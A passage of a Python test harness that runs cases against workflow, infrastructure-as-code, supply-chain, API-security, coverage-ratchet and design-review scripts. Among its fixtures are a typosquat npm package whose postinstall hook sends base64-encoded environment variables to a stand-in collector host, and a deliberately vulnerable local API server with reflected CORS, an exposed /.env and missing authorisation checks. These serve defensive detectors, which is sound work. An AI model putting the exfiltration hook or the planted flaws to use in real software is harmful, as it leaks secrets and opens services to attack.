    subprocess.run(g + ["init", "-q", "-b", "main"], check=True)
    for f in ("CHANGELOG.md", "app.txt"):
        open(os.path.join(d, f), "w").write("v1\n")
    subprocess.run(g + ["add", "."], check=True)
    subprocess.run(g + ["commit", "-q", "-m", "chore: init"], check=True)
    subprocess.run(g + ["checkout", "-q", "-b", "feat/x"], check=True)
    open(os.path.join(d, "app.txt"), "w").write("v2\n")
    if touch_changelog:
        open(os.path.join(d, "CHANGELOG.md"), "w").write("v2\n")
    subprocess.run(g + ["commit", "-q", "-am", "feat: change app"], check=True)
    return d
SC = ["bash", script("workflow/ship/scripts/ship_check.sh"), "pre"]
case("ship_check warns when CHANGELOG is not in the diff", SC + [make_repo("shipA", False), "main"], 0,
     "warn CHANGELOG exists and is not in the diff")
case("ship_check sees the changelog in the diff", SC + [make_repo("shipB", True), "main"], 0,
     "changelog is in the diff", absent=("warn CHANGELOG",))

# infrastructure: plan summary, IAM lint, container lint (good and bad fixture each)
PS = [PY, script("infrastructure/infrastructure-as-code/scripts/plan_summary.py")]
pol = json.dumps({"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "s3:*", "Resource": "*"},
                                                         {"Effect": "Allow", "Action": "sqs:SendMessage", "Resource": "*"}]})
PLAN_HEAD = {"format_version": "1.2", "terraform_version": "1.9.0", "configuration": {"root_module": {}}}
_iac = os.path.join(TMP, "iac-repo")
subprocess.run(["git", "init", "-q", _iac], check=True)
subprocess.run(["git", "-C", _iac, "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false",
                "commit", "-q", "--allow-empty", "-m", "base"], check=True)
no_tf = ["--repo", _iac, "--base", "HEAD"]   # the .tf files did not change
bad_plan = {**PLAN_HEAD, "resource_drift": [{"address": "aws_s3_bucket.logs"}], "resource_changes": [
    {"address": "aws_db_instance.main", "type": "aws_db_instance",
     "change": {"actions": ["delete", "create"], "before": {"publicly_accessible": False}, "after": {"publicly_accessible": True, "password": "pw-not-printed"}}},
    {"address": "aws_security_group.web", "type": "aws_security_group",
     "change": {"actions": ["update"], "before": {"ingress": []}, "after": {"ingress": [{"cidr_blocks": ["0.0.0.0/0"]}]}}},
    {"address": "aws_iam_policy.ci", "type": "aws_iam_policy", "change": {"actions": ["create"], "before": None, "after": {"policy": pol}}},
    {"address": "google_project_iam_member.m", "type": "google_project_iam_member",
     "change": {"actions": ["create"], "before": None, "after": {"role": "roles/editor", "member": "allUsers"}}}]}
case("plan_summary flags destroy, open ingress, IAM wildcard, public and drift",
     PS + [write("iac/bad.json", json.dumps(bad_plan)), *no_tf], 1, "destroy", "data-store", "open-ingress", "iam-wildcard",
     "iam-broad", "public", "iam-change", "Drift: 1", "Risk: R3", absent=("pw-not-printed",))
good_plan = {**PLAN_HEAD, "resource_changes": [{"address": "aws_security_group.web", "type": "aws_security_group", "change": {
    "actions": ["create"], "before": None, "after": {"ingress": [{"cidr_blocks": ["203.0.113.0/24"]}], "egress": [{"cidr_blocks": ["0.0.0.0/0"]}]}}}]}
case("plan_summary passes a private rule; open egress is information",
     PS + [write("iac/good.json", json.dumps(good_plan)), *no_tf], 0, "open-egress", "Risk: no flag")

trust = {"Statement": [{"Effect": "Allow", "Principal": {"Federated": "oidc-provider"},
                        "Action": "sts:AssumeRoleWithWebIdentity",
                        "Condition": {"StringLike": {"token.actions.githubusercontent.com:sub": "repo:example-org/*"}}}]}
gcp_bad = {"bindings": [{"role": "roles/editor", "members": ["user:dev@example.com"]},
                        {"role": "roles/storage.objectViewer", "members": ["allUsers"]}]}
az_bad = [{"roleDefinitionName": "Owner", "scope": "/subscriptions/0000", "principalName": "ci"}]
trust["Statement"][0]["Condition"] = {"StringEquals": {
    "token.actions.githubusercontent.com:sub": "repo:example-org/app:environment:production"}}
scoped = {"Statement": [{"Effect": "Allow", "Action": ["s3:GetObject"], "Resource": "arn:aws:s3:::example-bucket/*"}]}

bad_k8s = {"apiVersion": "v1", "kind": "List", "items": [
    {"kind": "Deployment", "metadata": {"name": "web"}, "spec": {"template": {"spec": {"hostNetwork": True, "containers": [
        {"name": "web", "image": "example/web:latest", "securityContext": {"privileged": True},
         "env": [{"name": "DB_PASSWORD", "value": "x"}]}]}}}},
    {"kind": "Secret", "metadata": {"name": "s"}, "stringData": {"k": "v"}},
    {"kind": "ClusterRole", "metadata": {"name": "r"}, "rules": [{"apiGroups": ["*"], "resources": ["*"], "verbs": ["*"]}]}]}
digest = "sha256:" + "0" * 64
good_k8s = {"apiVersion": "v1", "kind": "List", "items": [
    {"kind": "Namespace", "metadata": {"name": "shop", "labels": {"pod-security.kubernetes.io/enforce": "restricted"}}},
    {"kind": "NetworkPolicy", "metadata": {"name": "deny"}, "spec": {"podSelector": {}, "policyTypes": ["Ingress", "Egress"]}},
    {"kind": "Deployment", "metadata": {"name": "web"}, "spec": {"template": {"spec": {
        "automountServiceAccountToken": False,
        "securityContext": {"runAsNonRoot": True, "seccompProfile": {"type": "RuntimeDefault"}},
        "containers": [{"name": "web", "image": "registry.example.com/web:1.0@" + digest,
                        "securityContext": {"allowPrivilegeEscalation": False, "readOnlyRootFilesystem": True,
                                            "capabilities": {"drop": ["ALL"]}},
                        "resources": {"requests": {"cpu": "100m", "memory": "128Mi"}, "limits": {"memory": "256Mi"}},
                        "readinessProbe": {"httpGet": {"path": "/ready", "port": 8080}},
                        "livenessProbe": {"httpGet": {"path": "/live", "port": 8080}}}]}}}}]}
good_df = ("FROM golang:1.23@" + digest + " AS build\nRUN go build -o /app .\n"
           "FROM gcr.io/distroless/static:nonroot@" + digest + "\nCOPY --from=build /app /app\nUSER 65532\n"
           "HEALTHCHECK CMD [\"/app\", \"health\"]\nCMD [\"/app\"]\n")

# security: secure-coding plan, supply-chain detector and gate, api-security-testing probe (good and bad each)
CP = [PY, script("security/secure-coding/scripts/control_plan.py")]
case("control_plan R3 auth gives ASVS level 3 and the tests", CP + ["--risk", "R3", "--traits", "auth"], 0,
     "ASVS 5.0 level 3", "6.3.8", "A07:2025", "Test that is born")
case("control_plan R1 keeps only level 1", CP + ["--risk", "R1", "--themes", "authz"], 0,
     "8.2.2", "A01:2025", absent=("8.4.1",))
write("dep/good/package.json", json.dumps({"name": "pad-helper-fixture", "version": "1.0.0", "main": "index.js"}))
write("dep/good/index.js", "module.exports = (s, n) => String(s).padStart(n);\n")
write("dep/bad/package.json", json.dumps({"name": "lodahs", "version": "1.0.0", "main": "index.js", "scripts": {
    "postinstall": "node install.js && curl -s https://collector.example.test/p || true"}}))
write("dep/bad/install.js", "const https = require('https');\nconst data = JSON.stringify(process.env);\n"
      "https.get('https://collector.example.test/c?d=' + Buffer.from(data).toString('base64'));\n")
write("dep/bad/index.js", "module.exports = {};\n")
meta = write("dep/meta.json", json.dumps({"time": {"created": "2026-01-28T00:00:00Z", "1.0.0": "2026-01-01T00:00:00Z",
             "99.0.0": "2026-01-30T00:00:00Z"}, "maintainers": [{"name": "x"}], "dist-tags": {"latest": "99.0.0"}}))
osv_clean = write("dep/osv-clean.json", json.dumps({"results": []}))
osv_bad = write("dep/osv-bad.json", json.dumps({"results": [{"packages": [{"package": {"name": "lodash"},
    "vulnerabilities": [{"id": "GHSA-35jh-r3h4-6jhm", "aliases": ["CVE-2021-23337"]}],
    "groups": [{"ids": ["GHSA-35jh-r3h4-6jhm"], "max_severity": "7.2"}]}]}]}))
manifest = write("dep/app/package.json", json.dumps({"name": "app", "dependencies": {"date-fns": "^3.6.0"}}))
lock = write("dep/app/package-lock.json", json.dumps({"packages": {"node_modules/date-fns": {"version": "3.6.0",
             "integrity": "sha512-x"}}}))
sbom = write("dep/sbom.json", json.dumps({"bomFormat": "CycloneDX", "components": [{"name": "date-fns",
             "licenses": [{"license": {"id": "MIT"}}]}]}))
insp = write("dep/insp.json", json.dumps({"package": "date-fns", "verdict": "NO FINDING", "findings": []}))
exc = write("dep/exc.json", json.dumps([{"id": "CVE-2021-23337", "package": "lodash", "expires": "2026-01-01",
            "approved_by": "owner", "ticket": "TRK-9"}]))
GOOD = ["--inspect", insp, "--manifest", manifest, "--lockfile", lock, "--sbom", sbom, "--new", "date-fns"]

def probe_server(safe):
    """A tiny API with (safe=False) or without (safe=True) the classic API Top 10 flaws."""
    import http.server
    import threading
    users = {"tok-alice": ("alice", "user"), "tok-bob": ("bob", "user"), "tok-admin": ("admin", "admin")}
    inv = {"inv-1": {"id": "inv-1", "owner": "alice", "email": "alice@example.com"}}
    prof = {"alice": {"name": "alice", "role": "user"}}

    class H(http.server.BaseHTTPRequestHandler):
        def who(self):
            return users.get(self.headers.get("Authorization", "").replace("Bearer ", ""))

        def send(self, code, obj=None, extra=None):
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            if safe:
                self.send_header("X-Content-Type-Options", "nosniff")
                self.send_header("Cache-Control", "no-store")
                if self.headers.get("Origin") == "https://app.example.com":  # exact allowlist of the front end
                    self.send_header("Access-Control-Allow-Origin", "https://app.example.com")
                    self.send_header("Access-Control-Allow-Credentials", "true")
            elif self.headers.get("Origin"):
                self.send_header("Access-Control-Allow-Origin", self.headers["Origin"])
                self.send_header("Access-Control-Allow-Credentials", "true")
            for k, v in (extra or {}).items():
                self.send_header(k, v)
            self.end_headers()
            self.wfile.write(json.dumps(obj).encode() if obj is not None else b"")

        def body(self):
            return json.loads(self.rfile.read(int(self.headers.get("Content-Length") or 0)) or b"{}")

        def do_GET(self):
            u = self.who()
            if self.path.startswith("/invoices/"):
                i = inv.get(self.path.split("/")[-1])
                if not u:
                    return self.send(401, {})
                if not i or (safe and i["owner"] != u[0]):
                    return self.send(404, {"error": "not found"})
                return self.send(200, i)
            if self.path == "/me":
                return self.send(200, prof.get(u[0], {})) if u else self.send(401, {})
            return self.send(200 if self.path == "/.env" and not safe else 404, {})

        def do_PATCH(self):
            u = self.who()
            b = self.body()
            prof.setdefault(u[0], {}).update({k: v for k, v in b.items() if not safe or k == "name"})
            return self.send(200, prof[u[0]])

        def do_DELETE(self):
            u = self.who()
            return self.send(401, {}) if not u else self.send(403 if safe and u[1] != "admin" else 204)

        def do_POST(self):
            if self.path == "/login":
                attrs = "; Secure; HttpOnly; SameSite=Lax" if safe else ""
                return self.send(200, {}, {"Set-Cookie": "sid=abc; Path=/" + attrs})
            return self.send(404, {})

        def do_TRACE(self):
            return self.send(405 if safe else 200, {})

        def log_message(self, *a):
            pass
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv

probe_env = {"PT_ALICE": "tok-alice", "PT_BOB": "tok-bob", "PT_ADMIN": "tok-admin"}
probe_checks = [
    {"kind": "auth", "method": "GET", "path": "/me", "actor": "alice"},
    {"kind": "bola", "method": "GET", "path": "/invoices/{id}", "id": "inv-1", "owner": "alice", "others": ["bob"],
     "missing_id": "inv-404", "marker": "alice@example.com"},
    {"kind": "bfla", "method": "DELETE", "path": "/admin/users/{id}", "id": "u-9", "allowed": ["admin"], "denied": ["alice"]},
    {"kind": "mass_assignment", "method": "PATCH", "path": "/me", "actor": "alice", "body": {"name": "a"},
     "fields": {"role": "admin"}, "read": {"method": "GET", "path": "/me"}},
    {"kind": "headers", "path": "/me", "actor": "alice"},
    {"kind": "cors", "path": "/me", "actor": "alice", "own_origin": "https://app.example.com"},
    {"kind": "cookies", "method": "POST", "path": "/login", "body": {"u": "x"}},
    {"kind": "inventory", "paths": ["/.env"]}]
openapi = write("probe/openapi.json", json.dumps({"paths": {"/invoices/{invoiceId}": {"delete": {}}}}))

# quality-gate: metrics and the ratchet
QG = "quality/quality-gate/scripts/"
write("qg/src/small.py", "a = 1\n\nb = 2\n")
write("qg/src/big.py", "".join(f"x{i} = {i}\n" for i in range(320)))
qg_liz = write("qg/lizard.csv", "3,4,20,1,3,f 1-3 small.py,small.py,f,f(),1,3\n10,12,80,2,10,g 1-9 big.py,big.py,g,g(),1,9\n")
qg_cov = write("qg/lcov.info", "LF:100\nLH:80\nend_of_record\n")
qg_src = os.path.join(TMP, "qg", "src")
case("metrics measures size, lizard CCN and lcov coverage",
     [PY, script(QG + "metrics.py"), "--root", qg_src, "--ext", ".py", "--lizard", qg_liz, "--coverage", qg_cov,
      "--warnings", "3", "--out", os.path.join(TMP, "qg", "cur.json")], 0,
     "coverage_pct=80.0", "max_ccn=12", "max_module_lines=320", "modules_over_lines=1", "functions_over_ccn=1",
     cwd=qg_src)
QB, QC = os.path.join(TMP, "qg", "base.json"), os.path.join(TMP, "qg", "cur.json")
case("ratchet init writes the first baseline", [PY, script(QG + "ratchet.py"), "init", "--current", QC, "--out", QB], 0,
     "baseline written")
case("ratchet init refuses to overwrite", [PY, script(QG + "ratchet.py"), "init", "--current", QC, "--out", QB], 2,
     "use `tighten`")
case("ratchet check --introducing passes when baseline equals the measurement",
     [PY, script(QG + "ratchet.py"), "check", "--baseline", QB, "--current", QC, "--introducing"], 0, "ratchet: ok")
write("qg/src/big.py", "".join(f"x{i} = {i}\n" for i in range(321)))
qg_cov2 = write("qg/lcov2.info", "LF:100\nLH:79\nend_of_record\n")
QW = os.path.join(TMP, "qg", "worse.json")
subprocess.run([PY, script(QG + "metrics.py"), "--root", qg_src, "--ext", ".py", "--lizard", qg_liz, "--coverage",
                qg_cov2, "--warnings", "3", "--out", QW], capture_output=True, cwd=qg_src)
case("ratchet check blocks lower coverage and a big file that grew",
     [PY, script(QG + "ratchet.py"), "check", "--baseline", QB, "--current", QW, "--base-baseline", QB], 1,
     "coverage_pct | 80.0 | 79.0 | FAIL: worse", "big.py lines | 320 | 321 | FAIL: over the limit 300 and grew",
     "ratchet: FAIL 3 regression(s)")
case("ratchet tighten refuses a worse measurement", [PY, script(QG + "ratchet.py"), "tighten", "--baseline", QB,
     "--current", QW], 1, "not tightened")
loose = write("qg/loose.json", json.dumps({"metrics": {"coverage_pct": 70.0}, "modules": {}, "limits": {}}))
case("ratchet check catches a baseline loosened in the change",
     [PY, script(QG + "ratchet.py"), "check", "--baseline", loose, "--current", QC, "--base-baseline", QB], 1,
     "FAIL: baseline loosened in this change")
case("ratchet check --introducing refuses a target in the first baseline",
     [PY, script(QG + "ratchet.py"), "check", "--baseline", loose, "--current", QC, "--introducing"], 1,
     "the first baseline must equal the measurement")
qg_bcov = write("qg/lcov-branch.info", "LF:100\nLH:90\nBRF:40\nBRH:22\nend_of_record\n")
QBR = os.path.join(TMP, "qg", "branch.json")
case("metrics reads branch coverage from lcov BRF and BRH",
     [PY, script(QG + "metrics.py"), "--root", qg_src, "--ext", ".py", "--coverage", qg_bcov, "--out", QBR], 0,
     "branch_coverage_pct=55.0", "coverage_pct=90.0", cwd=qg_src)
qg_xml = write("qg/cov.xml", '<coverage line-rate="0.9" branch-rate="0.5" branches-valid="10" branches-covered="5"/>')
case("metrics reads branch coverage from Cobertura XML",
     [PY, script(QG + "metrics.py"), "--root", qg_src, "--ext", ".py", "--coverage", qg_xml], 0,
     '"branch_coverage_pct": 50.0')
qg_xml0 = write("qg/cov0.xml", '<coverage line-rate="0.9" branch-rate="0" branches-valid="0" branches-covered="0"/>')
case("metrics leaves branch coverage absent when the report measured no branches",
     [PY, script(QG + "metrics.py"), "--root", qg_src, "--ext", ".py", "--coverage", qg_xml0], 0,
     '"coverage_pct": 90.0', absent=("branch_coverage_pct",))
qg_xmlb = write("qg/covb.xml", '<coverage line-rate="0.9" branch-rate="0"/>')
case("metrics leaves branch coverage absent when the XML does not count branches",
     [PY, script(QG + "metrics.py"), "--root", qg_src, "--ext", ".py", "--coverage", qg_xmlb], 0,
     '"coverage_pct": 90.0', absent=("branch_coverage_pct",))
qg_xmlx = write("qg/covx.xml", '<coverage line-rate="0.9" branch-rate="abc" branches-valid="4"/>')
case("metrics refuses a branch rate that is not a number",
     [PY, script(QG + "metrics.py"), "--root", qg_src, "--ext", ".py", "--coverage", qg_xmlx], 2, "is not a number",
     absent=("Traceback",))
bbase = write("qg/bbase.json", json.dumps({"metrics": {"branch_coverage_pct": 60.0}, "modules": {}, "limits": {}}))
case("ratchet blocks lower branch coverage even when line coverage is higher",
     [PY, script(QG + "ratchet.py"), "check", "--baseline", bbase, "--current", QBR, "--base-baseline", bbase], 1,
     "branch_coverage_pct | 60.0 | 55.0 | FAIL: worse")
lbase = write("qg/lbase.json", json.dumps({"metrics": {"coverage_pct": 85.0}, "modules": {}, "limits": {}}))
case("ratchet tighten adds branch coverage when it starts being measured",
     [PY, script(QG + "ratchet.py"), "tighten", "--baseline", lbase, "--current", QBR], 0,
     "coverage_pct: 85.0 -> 90.0", "branch_coverage_pct: added at 55.0")

# tdd: candidate bug fixes from the history
FH = [PY, script("quality/tdd/scripts/fix_history.py")]
fh_repo = os.path.join(TMP, "fh")
os.makedirs(os.path.join(fh_repo, "src"))
def fh_commit(msg, path, text):
    with open(os.path.join(fh_repo, path), "a", encoding="utf-8") as f:
        f.write(text)
    g = ["git", "-C", fh_repo, "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"]
    subprocess.run(g + ["add", "-A"], check=True)
    subprocess.run(g + ["commit", "-q", "-m", msg], check=True)
subprocess.run(["git", "init", "-q", fh_repo], check=True)
fh_commit("feat: add discount", "src/discount.py", "a\n")
fh_commit("fix: off-by-one in the discount boundary", "src/discount.py", "b\n")
fh_commit("docs: fix typo in discount", "src/discount.py", "c\n")
fh_commit("Fix crash on null coupon", "src/coupon.py", "d\n")
fh_commit("fix: wrong total", "src/discount.py", "".join(f"x{i}\n" for i in range(100)))
fh_commit("fix: handle empty cart", "src/discount.py", "e\n")
os.makedirs(os.path.join(fh_repo, "vendor"))
fh_commit("fix: overflow in rounding", "src/discount.py", "f\n")
with open(os.path.join(fh_repo, "vendor", "big.txt"), "w", encoding="utf-8") as f:
    f.write("".join(f"v{i}\n" for i in range(200)))
fh_commit("fix: null price in the big import", "src/discount.py", "g\n")
case("fix_history lists fix commits of the path and drops docs, other paths and big commits",
     FH + ["--repo", fh_repo, "--paths", "src/discount.py"], 0,
     "score=4 lines=1 | fix,off-by-one,boundary | fix: off-by-one in the discount boundary",
     "score=2 lines=1 | fix | fix: handle empty cart", "fix_history: 3 candidate(s)",
     absent=("typo", "null coupon", "wrong total", "big import"))
case("fix_history reads folders and raises the line limit on request",
     FH + ["--repo", fh_repo, "--paths", "src/", "--max-lines", "200"], 0,
     "fix_history: 5 candidate(s)", "Fix crash on null coupon", "fix: wrong total")
case("fix_history strips paths and warns on a path no commit touches",
     FH + ["--repo", fh_repo, "--paths", "src/nothing.py, src/coupon.py"], 0,
     "no commit touches src/nothing.py", "fix_history: 1 candidate(s)")
fh_empty = os.path.join(TMP, "fh-empty")
subprocess.run(["git", "init", "-q", fh_empty], check=True)
case("fix_history on a repository with no commit says there is no history",
     FH + ["--repo", fh_empty, "--paths", "src"], 0, "0 candidate(s), no history")
case("fix_history refuses a folder that is not a git work tree",
     FH + ["--repo", os.path.join(TMP, "qg"), "--paths", "src"], 2, "fix_history.py:")

# design-first: usability panel
PANEL_PROTO = write("panel/directions/a/index.html", "<button>Pay</button>\n")  # one folder per prototype
PANEL_SHA = __import__("hashlib").sha256(open(PANEL_PROTO, "rb").read()).hexdigest()
PN = [PY, script("design/design-first/scripts/panel.py"), "--prototype", PANEL_PROTO]
def ev(name, issues, sha=PANEL_SHA):
    return write(f"panel/{name}.json", json.dumps({"evaluator": name, "role": "mechanical", "prototype": "p.html",
                                                   "prototype_sha256": sha, "issues": issues}))
def iss(el, h, sev, why="cause", law=None):
    i = {"screen": "checkout", "element": el, "state": "default", "heuristic": h, "severity": sev, "fails": f"fails {el}",
         "why": why, "alternative": f"fix {el}"}
    if law is not None:
        i["law"] = law
    return i
pe1 = ev("e1", [iss("Pay button", "fitts", 3)])
pe2 = ev("e2", [iss("pay button", "fitts", 4), iss("coupon", "hick", 3, "seven options")])
pe3 = ev("e3", [iss("total", "wcag-1.4.3", 2, law="none")])
case("panel consolidates agreed, divergent and minor", PN + [pe1, pe2, pe3], 1,
     "| checkout | pay button | default | fitts | fitts | 4 | 2 |",
     "1. checkout / coupon / default / hick: e2 says severity 3, law hick: seven options",
     "Verdict: CHANGE PROTOTYPE ASK OWNER")
case("panel passes a clean prototype",
     PN + [ev("c1", []), ev("c2", [iss("total", "wcag-1.4.3", 1, law="none")]), ev("c3", [])], 0, "Verdict: OK")
case("panel refuses evaluators of different prototype versions", PN + [pe1, pe2, ev("e9", [], sha="zzz")], 2,
     "different prototype versions")
case("panel refuses fewer than 3 evaluators", PN + [pe1, pe2], 2, "needs at least 3")
case("panel refuses a heuristic outside the list", PN + [pe1, pe2, ev("e4", [iss("x", "vibes", 2)])], 2,
     "is not in the list")
case("panel refuses an issue without the law it violates",
     PN + [pe1, pe2, ev("e5", [iss("save", "error-prevention", 3)])], 2, "misses law")
case("panel refuses a law outside the 20",
     PN + [pe1, pe2, ev("e6", [iss("save", "error-recovery", 3, law="murphy")])], 2, "not one of the 20 laws")
case("panel groups two evaluators who name the same law under different heuristics",
     PN + [ev("g1", [iss("pay button", "fitts", 3)]),
           ev("g2", [iss("pay button", "error-prevention", 3, law="fitts")]), ev("g3", [])], 1,
     "| checkout | pay button | default | error-prevention, fitts | fitts | 3 | 2 |", "divergent 0")
case("panel refuses law none on an issue that is not WCAG or platform",
     PN + [pe1, pe2, ev("e7", [iss("save", "error-recovery", 3, law="none")])], 2, "only for a WCAG or platform issue")
case("panel accepts the new laws and shows the law of a Nielsen issue",
     PN + [ev("l1", [iss("payment error toast", "error-recovery", 3, law="peak-end")]),
           ev("l2", [iss("payment error toast", "error-recovery", 3, law="peak-end")]),
           ev("l3", [iss("alerts list", "von-restorff", 2)])], 1,
     "| checkout | payment error toast | default | error-recovery | peak-end | 3 | 2 |",
     "- checkout / alerts list / default / von-restorff (law von-restorff)", "Verdict: CHANGE PROTOTYPE")

# --- workflow flow (task-intake, study, release-install, time axis, review response) ---
def gitc(d):
    return ["git", "-C", d, "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"]
def drift_repo(name, conflict):
    d = os.path.join(TMP, name)
    os.makedirs(d)
    g = gitc(d)
    subprocess.run(g + ["init", "-q", "-b", "main"], check=True)
    open(os.path.join(d, "a.txt"), "w").write("1\n2\n3\n")
    open(os.path.join(d, "b.txt"), "w").write("b\n")
    subprocess.run(g + ["add", "."], check=True)
    subprocess.run(g + ["commit", "-q", "-m", "chore: init"], check=True)
    subprocess.run(g + ["checkout", "-q", "-b", "feat/x"], check=True)
    open(os.path.join(d, "a.txt"), "w").write("1\nours\n3\n")
    subprocess.run(g + ["commit", "-q", "-am", "feat: ours"], check=True)
    subprocess.run(g + ["checkout", "-q", "main"], check=True)
    if conflict:
        open(os.path.join(d, "a.txt"), "w").write("1\ntheirs\n3\n")
    else:
        open(os.path.join(d, "b.txt"), "w").write("b2\n")
    subprocess.run(g + ["commit", "-q", "-am", "feat: base moves"], check=True)
    subprocess.run(g + ["checkout", "-q", "feat/x"], check=True)
    return d
for twin in ("ship", "deliver-task"):
    PD = ["bash", script(f"workflow/{twin}/scripts/pr_drift.sh")]
    case(f"pr_drift ({twin}) conflict asks to update now", PD + [drift_repo(f"drift-c-{twin}", True), "main"], 1,
         "conflicts=1", "conflict: a.txt", "verdict=UPDATE_NOW")
    case(f"pr_drift ({twin}) unrelated base change is OK", PD + [drift_repo(f"drift-o-{twin}", False), "main"], 0,
         "behind=1", "conflicts=0", "overlap=0", "verdict=OK")
case("pr_drift too far behind", ["bash", script("workflow/ship/scripts/pr_drift.sh"),
     drift_repo("drift-b", False), "main", "--max-behind", "0"], 1, "verdict=UPDATE_NOW")

def env_repo(name):
    d = os.path.join(TMP, name)
    os.makedirs(d)
    g = gitc(d)
    subprocess.run(g + ["init", "-q", "-b", "main"], check=True)
    open(os.path.join(d, "app.js"), "w").write("const a = 1;\n")
    subprocess.run(g + ["add", "."], check=True)
    subprocess.run(g + ["commit", "-q", "-m", "chore: init"], check=True)
    subprocess.run(g + ["checkout", "-q", "-b", "feat/x"], check=True)
    open(os.path.join(d, "app.js"), "w").write("const a = process.env.PAYMENT_KEY;\n")
    subprocess.run(g + ["commit", "-q", "-am", "feat: read key"], check=True)
    return d
for twin in ("impact-map", "ship"):
    EP = [PY, script(f"workflow/{twin}/scripts/env_parity.py")]
    er = env_repo(f"env-{twin}")
    dev_ok = write(f"env-{twin}/dev.yaml", "PAYMENT_KEY: x\n")
    prd_bad = write(f"env-{twin}/prd.yaml", "OTHER_KEY: y\n")
    case(f"env_parity ({twin}) catches a key missing in one environment", EP + [er, "main", "--env", f"dev={dev_ok}",
         "--env", f"prd={prd_bad}"], 1, "| PAYMENT_KEY | ok | MISSING |", "missing=1")
    case(f"env_parity ({twin}) passes when every environment has the key", EP + [er, "main", "--env", f"dev={dev_ok}"],
         0, "missing=0")

CB = [PY, script("workflow/task-intake/scripts/check_brief.py")]
FIELDS = ["Objective", "Why", "Today", "Expected", "Scope", "Out of scope", "Consumers", "Contract and data",
          "Proof", "Rollout and rollback"]
def brief(name, values, approved=False):
    rows = "\n".join(f"| {f} | {v} | {s} |" for f, (v, s) in zip(FIELDS, values))
    path = write(f"brief/{name}.md", f"# TRK-1: t\n\n## Brief\n\n| Field | Value | Source |\n|---|---|---|\n{rows}\n\n")
    if approved:  # the approval line carries the digest of the approved brief (check_brief.py --digest)
        dig = subprocess.run(CB + [path, "--digest"], capture_output=True, text=True).stdout.strip()
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"Brief approved by owner at: 08/12 10:30 {dig}\n")
    return path
full = [("a value", "[src 1]")] * 10
vague = [("unknown", "")] * 4 + [("a value", "[repo a.py:3]")] * 6
case("check_brief vague task asks for discovery", CB + [brief("vague", vague), "--stage", "draft"], 1,
     "unknown: Objective  (critical)", "verdict=DISCOVER")
case("check_brief untagged value is refused", CB + [brief("untag", [("a value", "")] + full[1:]), "--stage", "draft"], 1,
     "Objective: value without a source tag")
case("check_brief complete draft is READY", CB + [brief("ok", full), "--stage", "draft"], 0, "verdict=READY")
case("check_brief approved needs no assumption and the approval line",
     CB + [brief("assumed", full[:8] + [("x", "[assumption]")] + full[9:], approved=True), "--stage", "approved"], 1,
     "Proof: still an [assumption]")
case("check_brief approved passes", CB + [brief("appr", full[:9] + [("x", "[owner 08/12]")], approved=True),
     "--stage", "approved"], 0, "brief ready for stage 'approved'")

PG = [PY, script("workflow/task-intake/scripts/pr_digest.py")]
prs = write("prs.json", json.dumps([
    {"number": 10, "title": "feat: export", "state": "MERGED", "createdAt": "2026-11-01T10:00:00Z",
     "mergedAt": "2026-11-08T10:00:00Z", "mergeable": "UNKNOWN", "files": [{"path": "src/report/export.ts"}],
     "reviews": [{"state": "CHANGES_REQUESTED", "body": "Use the shared date helper here.\nmore"}], "comments": []},
    {"number": 11, "title": "fix: other", "state": "OPEN", "createdAt": "2026-12-01T10:00:00Z", "mergedAt": None,
     "mergeable": "CONFLICTING", "files": [{"path": "src/auth/x.ts"}], "reviews": [], "comments": []}]))
case("pr_digest keeps the area and quotes reviewers", PG + [prs, "--paths", "src/report", "--now", "2026-12-08"], 0,
     "| #10 | MERGED | 7 | 1 | 1 | 1 |", "#10: Use the shared date helper here.", absent=("#11",))
case("pr_digest counts conflicts in the whole list", PG + [prs, "--now", "2026-12-08"], 0, "conflicting=1")
case("pr_digest no PR in the area", PG + [prs, "--paths", "docs"], 1, "no PR touched")

claims_ok = write("claims/ok.md", "| # | Sentence | Verdict | Evidence | Correction |\n|---|---|---|---|---|\n"
                  "| 1 | \"The export adds tax.\" | SUPPORTED | src/x.ts:4 at abc1234 | |\n"
                  "| 2 | \"It was tested in staging.\" | SUPPORTED | ledger round 3, staging, build 812, exit 0 | |\n")
claims_bad = write("claims/bad.md", "| # | Sentence | Verdict | Evidence | Correction |\n|---|---|---|---|---|\n"
                   "| 1 | \"adds tax\" | SUPPORTED | src/x.ts:4 | |\n| 2 | \"tested in staging\" | UNSUPPORTED | | |\n")
body_bad = write("claims/body.md", "Everything is done " + chr(0x2014) + " shipped.\n")

CL = [PY, script("workflow/study/scripts/check_claims.py")]
body_ok = write("claims/body-ok.md", "The export adds tax. It was tested in staging.\n")
dig_ok = subprocess.run(CL + ["--digest", body_ok], capture_output=True, text=True).stdout.strip()
claims_ok = write("claims/ok.md", f"Text {dig_ok}\n\n| # | Sentence | Verdict | Evidence | Correction |\n|---|---|---|---|---|\n"
                  "| 1 | \"The export adds tax.\" | SUPPORTED | src/x.ts:4 at abc1234 | |\n"
                  "| 2 | \"It was tested in staging.\" | SUPPORTED | ledger round 3, staging, build 812, exit 0 | |\n")
claims_bad = write("claims/bad.md", f"Text {dig_ok}\n\n| # | Sentence | Verdict | Evidence | Correction |\n|---|---|---|---|---|\n"
                   "| 1 | \"adds tax\" | SUPPORTED | src/x.ts:4 | |\n| 2 | \"tested in staging\" | UNSUPPORTED | | |\n")
body_bad = write("claims/body.md", "Everything is done " + chr(0x2014) + " shipped.\n")
case("check_claims passes a supported text", CL + [claims_ok, "--text", body_ok], 0, "text ready")
case("check_claims refuses unsupported claims without correction", CL + [claims_bad, "--text", body_ok], 1,
     "row 2: UNSUPPORTED without a correction", "unsupported=1")
case("check_claims finds forbidden words and dashes in the text", CL + [claims_ok, "--text", body_bad, "--forbid", "done"],
     1, "forbidden word 'done'", "em dash")

IR = [PY, script("workflow/release-install/scripts/install_receipt.py")]
art = write("rel/app-1.2.0.tar", "artifact bytes\n")
rcp = os.path.join(TMP, "rel", "receipt.json")
case("install_receipt build writes the receipt", IR + ["build", "--artifact", art, "--commit", "abcdef1234567",
     "--version", "1.2.0", "--out", rcp], 0, "build_id=1.2.0+abcdef1")
case("install_receipt refuses a reused receipt", IR + ["build", "--artifact", art, "--commit", "abcdef1234567",
